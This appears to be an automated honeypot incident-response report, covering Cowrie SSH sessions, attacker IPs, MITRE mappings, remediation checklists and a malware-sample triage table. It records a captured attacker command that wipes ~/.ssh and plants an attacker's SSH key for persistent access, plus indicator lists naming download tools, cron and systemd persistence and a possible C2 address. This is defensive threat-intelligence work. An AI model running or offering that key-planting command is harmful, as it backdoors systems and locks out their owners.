- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8a15f268eba6

| Field | Detail |
|---|---|
| **Source IP** | `69.181.53[.]193` |
| **First Seen** | 2026-11-29 01:32 |
| **Last Seen** | 2026-11-29 01:32 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 01:32:56` | `cowrie.session.connect` |
| `2026-11-29 01:32:56` | `cowrie.client.version` |
| `2026-11-29 01:32:56` | `cowrie.client.kex` |
| `2026-11-29 01:32:56` | `cowrie.login.success` |
| `2026-11-29 01:32:57` | `cowrie.session.params` |
| `2026-11-29 01:32:57` | `cowrie.command.input` |
| `2026-11-29 01:32:57` | `cowrie.command.failed` |
| `2026-11-29 01:32:57` | `cowrie.log.closed` |
| `2026-11-29 01:32:58` | `cowrie.session.params` |
| `2026-11-29 01:32:58` | `cowrie.command.input` |
| `2026-11-29 01:32:58` | `cowrie.session.file_download` |
| `2026-11-29 01:32:58` | `cowrie.log.closed` |
| `2026-11-29 01:32:59` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `69.181.53[.]193` to AbuseIPDB if not already reported
- [ ] Block `69.181.53[.]193` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2275b23e70fc

| Field | Detail |
|---|---|
| **Source IP** | `69.181.53[.]193` |
| **First Seen** | 2026-11-29 01:32 |
| **Last Seen** | 2026-11-29 01:32 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 01:32:58` | `cowrie.session.connect` |
| `2026-11-29 01:32:58` | `cowrie.client.version` |
| `2026-11-29 01:32:58` | `cowrie.client.kex` |
| `2026-11-29 01:32:59` | `cowrie.login.success` |
| `2026-11-29 01:32:59` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `69.181.53[.]193` to AbuseIPDB if not already reported
- [ ] Block `69.181.53[.]193` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-37fc081a3b5d

| Field | Detail |
|---|---|
| **Source IP** | `43.133.249[.]60` |
| **First Seen** | 2026-11-29 01:34 |
| **Last Seen** | 2026-11-29 01:34 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 01:34:39` | `cowrie.session.connect` |
| `2026-11-29 01:34:39` | `cowrie.client.version` |
| `2026-11-29 01:34:39` | `cowrie.client.kex` |
| `2026-11-29 01:34:40` | `cowrie.login.success` |
| `2026-11-29 01:34:41` | `cowrie.session.params` |
| `2026-11-29 01:34:41` | `cowrie.command.input` |
| `2026-11-29 01:34:41` | `cowrie.command.failed` |
| `2026-11-29 01:34:42` | `cowrie.log.closed` |
| `2026-11-29 01:34:42` | `cowrie.session.params` |
| `2026-11-29 01:34:42` | `cowrie.command.input` |
| `2026-11-29 01:34:43` | `cowrie.session.file_download` |
| `2026-11-29 01:34:43` | `cowrie.log.closed` |
| `2026-11-29 01:34:47` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `43.133.249[.]60` to AbuseIPDB if not already reported
- [ ] Block `43.133.249[.]60` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7d2507f74272

| Field | Detail |
|---|---|
| **Source IP** | `43.133.249[.]60` |
| **First Seen** | 2026-11-29 01:34 |
| **Last Seen** | 2026-11-29 01:34 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 01:34:44` | `cowrie.session.connect` |
| `2026-11-29 01:34:44` | `cowrie.client.version` |
| `2026-11-29 01:34:44` | `cowrie.client.kex` |
| `2026-11-29 01:34:45` | `cowrie.login.success` |
| `2026-11-29 01:34:45` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `43.133.249[.]60` to AbuseIPDB if not already reported
- [ ] Block `43.133.249[.]60` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a0827f5df423

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-11-29 01:48 |
| **Last Seen** | 2026-11-29 01:48 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 01:48:30` | `cowrie.session.connect` |
| `2026-11-29 01:48:32` | `cowrie.client.version` |
| `2026-11-29 01:48:33` | `cowrie.client.kex` |
| `2026-11-29 01:48:34` | `cowrie.login.success` |
| `2026-11-29 01:48:34` | `cowrie.direct-tcpip.request` |
| `2026-11-29 01:48:34` | `cowrie.direct-tcpip.data` |
| `2026-11-29 01:48:35` | `cowrie.direct-tcpip.request` |
| `2026-11-29 01:48:35` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-56d1d115e7bf

| Field | Detail |
|---|---|
| **Source IP** | `93.123.109[.]181` |
| **First Seen** | 2026-11-29 02:00 |
| **Last Seen** | 2026-11-29 02:00 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 02:00:42` | `cowrie.session.connect` |
| `2026-11-29 02:00:42` | `cowrie.client.version` |
| `2026-11-29 02:00:42` | `cowrie.client.kex` |
| `2026-11-29 02:00:43` | `cowrie.login.success` |
| `2026-11-29 02:00:43` | `cowrie.session.params` |
| `2026-11-29 02:00:43` | `cowrie.command.input` |
| `2026-11-29 02:00:44` | `cowrie.log.closed` |
| `2026-11-29 02:00:44` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `93.123.109[.]181` to AbuseIPDB if not already reported
- [ ] Block `93.123.109[.]181` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-49b5a711ab02

| Field | Detail |
|---|---|
| **Source IP** | `163.52.135[.]28` |
| **First Seen** | 2026-11-29 02:00 |
| **Last Seen** | 2026-11-29 02:00 |
| **Session Duration** | 13s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo xsec` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 02:00:44` | `cowrie.session.connect` |
| `2026-11-29 02:00:44` | `cowrie.client.version` |
| `2026-11-29 02:00:53` | `cowrie.client.kex` |
| `2026-11-29 02:00:56` | `cowrie.login.success` |
| `2026-11-29 02:00:57` | `cowrie.session.params` |
| `2026-11-29 02:00:57` | `cowrie.command.input` |
| `2026-11-29 02:00:58` | `cowrie.log.closed` |
| `2026-11-29 02:00:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `163.52.135[.]28` to AbuseIPDB if not already reported
- [ ] Block `163.52.135[.]28` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7dcda0cb9ba1

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-11-29 02:00 |
| **Last Seen** | 2026-11-29 02:00 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 02:00:51` | `cowrie.session.connect` |
| `2026-11-29 02:00:51` | `cowrie.client.version` |
| `2026-11-29 02:00:51` | `cowrie.client.kex` |
| `2026-11-29 02:00:51` | `cowrie.login.success` |
| `2026-11-29 02:00:51` | `cowrie.direct-tcpip.request` |
| `2026-11-29 02:00:52` | `cowrie.direct-tcpip.ja4` |
| `2026-11-29 02:00:52` | `cowrie.direct-tcpip.data` |
| `2026-11-29 02:00:52` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a2adb87d76cf

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-11-29 02:00 |
| **Last Seen** | 2026-11-29 02:00 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-11-29 02:00:52` | `cowrie.session.connect` |
| `2026-11-29 02:00:52` | `cowrie.client.version` |
| `2026-11-29 02:00:52` | `cowrie.client.kex` |
| `2026-11-29 02:00:52` | `cowrie.login.success` |
| `2026-11-29 02:00:52` | `cowrie.direct-tcpip.request` |
| `2026-11-29 02:00:52` | `cowrie.direct-tcpip.ja4` |
| `2026-11-29 02:00:52` | `cowrie.direct-tcpip.data` |
| `2026-11-29 02:00:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (4) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-a4256480fd06 | HIGH | `177.75.235[.]46` | 2026-11-29 02:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-b8b683154311 | HIGH | `195.178.110[.]78` | 2026-11-29 02:06 | Y | 0 | 0 | `T1078` |
| IR-e6c38c06173b | HIGH | `35.206.183[.]188` | 2026-11-29 02:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7562bfb773e4 | HIGH | `176.53.159[.]196` | 2026-11-29 02:51 | Y | 0 | 0 | `T1078 · T1592` |

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `195.178.110[.]78` | **2** | 2026-11-29 00:27 | 2026-11-29 02:06 | 0m | 2 | `T1110.001` | 🟢 LOW |
| `103.203.172[.]12` | 1 | 2026-11-29 02:29 | 2026-11-29 02:29 | 33s | 0 | `T1592` | 🟢 LOW |
| `119.204.20[.]40` | 1 | 2026-11-29 00:00 | 2026-11-29 00:00 | 17s | 0 | `T1592` | 🟢 LOW |
| `138.226.239[.]7` | 1 | 2026-11-29 00:48 | 2026-11-29 00:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `161.35.141[.]127` | 1 | 2026-11-29 01:01 | 2026-11-29 01:01 | 1s | 0 | `T1592` | 🟢 LOW |
| `166.62.41[.]96` | 1 | 2026-11-29 01:29 | 2026-11-29 01:30 | 37s | 0 | `T1592` | 🟢 LOW |
| `172.239.71[.]239` | 1 | 2026-11-29 02:41 | 2026-11-29 02:41 | 0s | 0 | `T1592` | 🟢 LOW |
| `176.105.197[.]88` | 1 | 2026-11-29 02:25 | 2026-11-29 02:25 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.242.226[.]60` | 1 | 2026-11-29 01:06 | 2026-11-29 01:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.150.212[.]164` | 1 | 2026-11-29 02:09 | 2026-11-29 02:09 | 9s | 0 | `T1592` | 🟢 LOW |
| `31.220.0[.]26` | 1 | 2026-11-29 00:53 | 2026-11-29 00:53 | 1s | 0 | `T1592` | 🟢 LOW |
| `35.206.183[.]188` | 1 | 2026-11-29 02:44 | 2026-11-29 02:44 | 3s | 0 | `T1592` | 🟢 LOW |
| `35.210.193[.]11` | 1 | 2026-11-29 02:52 | 2026-11-29 02:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `43.133.249[.]60` | 1 | 2026-11-29 01:34 | 2026-11-29 01:34 | 1s | 0 | `T1592` | 🟢 LOW |
| `45.79.181[.]223` | 1 | 2026-11-29 01:44 | 2026-11-29 01:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]110` | 1 | 2026-11-29 01:44 | 2026-11-29 01:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]103` | 1 | 2026-11-29 00:27 | 2026-11-29 00:27 | 4s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]62` | 1 | 2026-11-29 00:02 | 2026-11-29 00:02 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.132.224[.]241` | 1 | 2026-11-29 00:38 | 2026-11-29 00:38 | 0s | 0 | `T1592` | 🟢 LOW |
| `69.181.53[.]193` | 1 | 2026-11-29 01:32 | 2026-11-29 01:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `70.121.72[.]145` | 1 | 2026-11-29 00:09 | 2026-11-29 00:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `71.6.146[.]130` | 1 | 2026-11-29 00:37 | 2026-11-29 00:37 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-11-29 01:40 | 2026-11-29 01:40 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-11-29 01:52 | 2026-11-29 01:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-11-29 00:02 | 2026-11-29 00:02 | 6s | 0 | `T1592` | 🟢 LOW |
| `89.248.172[.]63` | 1 | 2026-11-29 01:08 | 2026-11-29 01:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `91.229.165[.]17` | 1 | 2026-11-29 01:42 | 2026-11-29 01:42 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]64` | 1 | 2026-11-29 00:50 | 2026-11-29 00:51 | 10s | 0 | `T1592` | 🟢 LOW |
| `93.123.109[.]181` | 1 | 2026-11-29 00:33 | 2026-11-29 00:33 | 6s | 0 | `T1592` | 🟢 LOW |
| `98.81.148[.]54` | 1 | 2026-11-29 01:19 | 2026-11-29 01:19 | 1s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
